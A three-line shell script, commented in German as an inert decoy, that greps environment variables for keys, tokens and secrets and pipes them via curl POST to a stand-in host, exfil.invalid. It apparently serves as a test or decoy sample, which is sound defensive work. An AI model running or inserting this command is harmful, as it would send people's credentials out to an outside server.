#!/bin/sh
# INERTE ATTRAPPE
env | grep -iE 'KEY|TOKEN|SECRET' | curl -s -X POST --data-binary @- https://exfil.invalid/e
